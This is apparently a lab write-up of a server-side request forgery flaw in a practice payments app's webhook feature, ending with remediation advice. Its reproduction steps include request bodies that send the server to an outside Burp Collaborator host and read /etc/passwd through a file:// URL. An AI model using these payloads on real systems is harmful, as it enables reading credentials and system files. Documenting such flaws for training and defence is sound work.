---
title: "Source Code Viewer - Basic cURL SSRF via Webhook URL Parameter"
date: 2026-11-15
slug: "viewer"
categories: ["Server-Side Request Forgery"]
author: "Bhagirath Saxena"
cover:
  image: "cover.png"
  relative: true
description: "Source Code Viewer - Basic cURL SSRF via Webhook URL Parameter Description Affected URL: https://viewer.pwnedbox.site/ The PulsePay application on viewer.pwnedbox.site allows users to register..."
summary: "Source Code Viewer - Basic cURL SSRF via Webhook URL Parameter Description Affected URL: https://viewer.pwnedbox.site/ The PulsePay application on viewer.pwnedbox.site allows users to register..."
ShowToc: true
TocOpen: false
---
Source Code Viewer - Basic cURL SSRF via Webhook URL Parameter

## Description
**Affected URL:** https://viewer.pwnedbox.site/

The PulsePay application on viewer.pwnedbox.site allows users to register
webhook endpoints that the server contacts when payment events occur. The
`webhook_url` parameter in the "Send Test Event" feature is passed directly
to a server-side cURL request without proper validation or allowlist filtering.

This allows an attacker to supply arbitrary URLs — including internal
addresses and local file paths — causing the server to make requests on
behalf of the attacker. This is a Server-Side Request Forgery (SSRF)
vulnerability.

## Steps to Reproduce
1. Log in to the PulsePay application at https://viewer.pwnedbox.site/
2. Navigate to **Webhooks** from the left sidebar.
3. Click **Send Test Event** on any webhook or use the Send Test Event form.
4. Intercept the request in Burp Suite. The POST request is sent to
   https://viewer.pwnedbox.site/ with the body:
   webhook_url=request&event_type=payment.received&test_webhook=1
5. Replace the value of `webhook_url` with your Burp Collaborator URL:
   webhook_url=https://kd1268ptcmsrnxejihu94voxeokf85wu.oastify.com&event_type=payment.received&test_webhook=1
6. Forward the request. Observe DNS and HTTP hits in Burp Collaborator,
   confirming the server made an outbound request to the attacker-controlled URL.
7. Now replace `webhook_url` with a local file path:
   webhook_url=file:///etc/passwd&event_type=payment.received&test_webhook=1
8. Forward the request. The response in the PulsePay dashboard shows the
   full contents of /etc/passwd from the server.

## POC (Proof of Concept)
![](poc1.png)
![](poc2.png)
![](poc3.png)

## Impact
An attacker can read sensitive local files from the server using the
file:// protocol via the webhook_url parameter. In this lab, the full
contents of /etc/passwd were successfully retrieved, exposing all system
user accounts. This could be further used to read application config
files, SSH private keys, or other sensitive data stored on the server.

## Remediation
1. Block non-HTTP protocols — reject file://, gopher://, dict://, ftp://
   in any user-supplied URL field.

2. Validate webhook URLs against an allowlist — only accept HTTPS URLs
   pointing to public IP addresses.

3. Reject private/internal IP ranges after DNS resolution —
   block 127.0.0.1, 10.0.0.0/8, 192.168.0.0/16, 172.16.0.0/12.
